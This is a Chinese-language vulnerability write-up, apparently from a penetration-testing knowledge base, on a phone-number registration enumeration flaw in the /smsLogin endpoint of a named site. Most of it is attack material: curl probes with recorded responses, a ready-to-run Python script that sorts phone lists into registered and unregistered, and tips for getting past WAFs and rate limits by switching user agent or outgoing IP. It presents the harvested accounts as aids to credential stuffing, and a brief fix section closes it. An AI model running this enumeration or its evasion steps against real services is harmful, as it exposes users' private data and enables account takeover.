# jiaotuai /smsLogin 手机号注册存在性枚举 oracle（无图形验证码）

## 0 一句话结论
`POST /smsLogin` 只要求 `phonenumber` + `smsCode` 两个字段，无图形验证码、无登录态；服务端校验顺序为「先查该手机号是否已注册 → 再校验短信码」。已注册号走验证码分支，未注册号直接回账号不存在，两句回显稳定可区分，构成零成本手机号注册存在性 oracle，可批量枚举站内账号。

本目标同一套若依系统的其他短信面已经入库，本条只记 `/smsLogin` 的枚举口径：
- KB 579：`/captchaSms` 未鉴权 + `/api/v1/user/sendPhoneCode` 零鉴权短信轰炸 + `/api/v1/user/login` 的「码已下发/未下发」oracle。
- KB 580：`/login` 用户名枚举（账号不存在 vs 密码错误N次）。
- 本条：`/smsLogin` 手机号是否注册，与验证码是否下发无关。

## 1 适用面（换目标怎么认）
- 若依系 Spring Boot，统一响应 `{"code":...,"msg":"...","data":null}`，HTTP 外壳恒 200。
- 入口形态：`POST /smsLogin`，JSON 字段 `phonenumber` + `smsCode`。
- 前端入口：`www.jiaotuai.cn` 登录框「短信登录」；同名后端 `bate.jiaotuai.cn`、`api.jiaotuai.cn`。
- 未注册文案里直接拼号码：`对不起, 您的账号：<号码> 不存在.`；已注册文案为验证码分支：`验证码已失效`。
- 旁路确认：`GET /v3/api-docs` 匿名可读，`paths` 里 `POST /smsLogin` 的 `security` 为 `none`，`summary` 为「短信登录」。

## 2 前置条件
- `bate.jiaotuai.cn`（43.138.136.83:443）可达。
- 无需账号、Cookie、Token、图形验证码。
- 执行机挂 HTTP 代理时必须加 `--noproxy '*'`，否则回显被分流后判据失真。
- 全程只填假码 `0000`，不触发短信：未注册号在账号查询阶段即返回，不会进入发码链路。

## 3 复现步骤（2026-11-14 实测回显）

### 3.1 两发基线对照（同一入口、同一假码）
```bash
T=https://bate.jiaotuai.cn
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64)'

# 已注册号（清单里的已知存在账号）
curl -sk --noproxy '*' -X POST "$T/smsLogin" \
  -H 'Content-Type: application/json' -H "User-Agent: $UA" \
  -d '{"phonenumber":"15888888888","smsCode":"0000"}'

# 未注册号
curl -sk --noproxy '*' -X POST "$T/smsLogin" \
  -H 'Content-Type: application/json' -H "User-Agent: $UA" \
  -d '{"phonenumber":"13000000001","smsCode":"0000"}'
```

实测回显：
```http
# 15888888888
HTTP/2 200
{"code":500,"msg":"验证码已失效","data":null}

# 13000000001
HTTP/2 200
{"code":500,"msg":"对不起, 您的账号：13000000001 不存在.","data":null}
```

批量对照（固定假码 0000，7 发全部稳定）：
```text
15888888888 => 验证码已失效
13800138000 => 账号不存在
13900000000 => 账号不存在
13000000001 => 账号不存在
13000000002 => 账号不存在
19999999999 => 账号不存在
12345678901 => 账号不存在
```

### 3.2 证明无图形验证码、只强制短信码
```bash
# 带常见图形验证码字段，回显不变
curl -sk --noproxy '*' -X POST "$T/smsLogin" -H 'Content-Type: application/json' \
  -d '{"phonenumber":"15888888888","smsCode":"0000","captcha":"abcd","uuid":"x"}'
# => {"code":500,"msg":"验证码已失效","data":null}

# smsCode 置空 / 省略 / 空对象
curl -sk --noproxy '*' -X POST "$T/smsLogin" -H 'Content-Type: application/json' \
  -d '{"phonenumber":"15888888888","smsCode":""}'
# => {"code":500,"msg":"短信验证码不能为空","data":null}
```

结论：`captcha`/`uuid` 不参与判断；唯一强制字段是 `phonenumber` + `smsCode`。

### 3.3 批量枚举脚本（1.5s 间隔，输出 CSV + 置信度）
```python
#!/usr/bin/env python3
# 用法: python3 smslogin_enum.py phones.txt out.csv
import sys, time, csv, requests
requests.packages.urllib3.disable_warnings()

BASE = "https://bate.jiaotuai.cn"
H = {"Content-Type": "application/json",
     "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"}

def probe(phone):
    r = requests.post(BASE + "/smsLogin", headers=H,
                      json={"phonenumber": phone, "smsCode": "0000"},
                      verify=False, timeout=20)
    try:
        d = r.json()
    except Exception:
        return phone, "PARSE_ERR", r.text[:120], "low"
    m = d.get("msg", "") or ""
    if "不存在" in m:
        return phone, "UNREGISTERED", m, "high"
    if ("验证码已失效" in m) or ("验证码错误" in m) or ("输入错误" in m):
        return phone, "REGISTERED", m, "high"
    return phone, "UNKNOWN", m, "low"

if __name__ == "__main__":
    phones = [l.strip() for l in open(sys.argv[1], encoding="utf-8") if l.strip()]
    with open(sys.argv[2], "w", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        w.writerow(["phone", "verdict", "msg", "confidence"])
        for p in phones:
            row = probe(p)
            w.writerow(row)
            print(",".join(row), flush=True)
            time.sleep(1.5)   # 单线程限速；遇 429 退避 60s
```

```bash
printf '15888888888\n13000000001\n13800138000\n' > phones.txt
python3 smslogin_enum.py phones.txt out.csv
```

### 3.4 同目标 `/captchaSms` 的当前形态（旁证，不重复展开）
```bash
curl -sk --noproxy '*' -X POST "$T/captchaSms" -H 'Content-Type: application/json' -d '{"phonenumber":"13012345678"}'
# => {"code":500,"msg":"Request method 'POST' not supported","data":null}

curl -sk --noproxy '*' "$T/captchaSms?phonenumber=13012345678"
# => {"code":500,"msg":"TemplateCode is mandatory for this action.","data":null}
```
该接口当前只认 GET，未鉴权直达阿里云短信 SDK；POST 形态返回 405。完整短信链路与限额矩阵见 KB 579。

## 4 判定成立的条件（全中才落 finding）
1. 同一入口、同一 `smsCode`，两发对照回显不同；
2. 未注册侧文案含号码本身或明确的「账号不存在」；
3. 已注册侧返回验证码分支（`验证码已失效` / `验证码错误` / `输入错误N次`），而非账号不存在；
4. 去掉 `captcha`/`uuid` 字段后回显不变；
5. 同一号码重复三次结果一致（排除偶发缓存）。

## 5 失败时的常见原因
| 现象 | 原因 | 处置 |
|---|---|---|
| 两类号码回显相同（统一「验证码错误」） | 已修：先校验短信码再查账号 | 换 `/login`、`/api/v1/user/login` 等其他 oracle 口径 |
| 429 / 滑块 / 验证码页 | 网关或应用层频控 | 降速到 ≥3s/发，或换出口；保留对照证据 |
| 返回「手机号格式错误」 | 号段/位数不符 | 按目标国家改号段（+86 为 11 位） |
| 回显变成 HTML/WAF 页 | 命中 WAF | 换 UA、HTTP/1.1、出口 |
| 本机代理回显异常 | 代理改写/分流 | `curl --noproxy '*'` |
| 已注册号也回「账号不存在」 | 该号仅存在于其他库/已注销 | 换已知真实注册号重建基线 |

## 6 影响面
- 匿名批量判定任意 11 位手机号是否注册本站，产出高价值账号清单。
- 与 `/login` 用户名枚举、`/api/v1/user/login` 码存在性 oracle 组成三口径交叉，提升撞库与定向触达的命中率。
- 枚举本身不消耗短信额度，单线程 1.5s 间隔即可稳定跑量。

## 7 修复口径
- `/smsLogin` 统一未注册与已注册的失败文案，账号存在性判断挪到短信码校验通过之后。
- 登录前置图形/滑块验证码，并在服务端用第三方 SDK 校验 `ticket` + `randstr`。
- 按 IP + 设备指纹 + 号码三维频控，异常枚举直接封禁。
- 未注册号同样返回通用失败文案，响应体不带号码回显。